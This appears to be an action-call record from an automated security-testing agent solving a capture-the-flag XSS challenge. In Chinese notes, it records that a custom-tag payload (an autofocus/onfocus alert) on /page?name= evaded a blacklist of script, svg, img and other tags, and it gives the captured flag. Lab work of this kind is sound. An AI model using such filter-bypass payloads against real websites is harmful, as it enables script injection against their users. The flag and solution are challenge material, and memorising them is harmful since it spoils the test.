# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"close":[{"id":"t2","outcome":"resolved","reason":"在 /page?name= 验证成功：GET /page?name=%3Cz+autofocus+onfocus%3D%22alert%28%27XSS%27%29%22%3E 返回 200，body 出现 success_umbrella.png + Congratulations + flag；而 \u003cscript\u003e/\u003csvg\u003e/\u003cimg\u003e/\u003cbody\u003e/\u003cdetails\u003e/\u003cmarquee\u003e/\u003ca\u003e/\u003cselect\u003e/\u003cvideo\u003e 全部被黑名单拦截，alert(/XSS/) 被判定失败，构成可区分对照。","refs":["11_do_http_request_xss_z_tag_bypass"]},{"id":"t3","outcome":"resolved","reason":"flag 已获得：flag{9541cc02-59a2-4171-8d30-5530ec31d825}，复现请求 GET /page?name=%3Cz+autofocus+onfocus%3D%22alert%28%27XSS%27%29%22%3E 已记录；证据 xss-umbrella-page-name-bypass 已沉淀，vulnerability risk 已上报风险库（risk_hash 0c4356d46d02428711b7fc16e1b5334c）。","refs":["xss-umbrella-page-name-bypass","risk:0c4356d46d02428711b7fc16e1b5334c"]}]}}
```

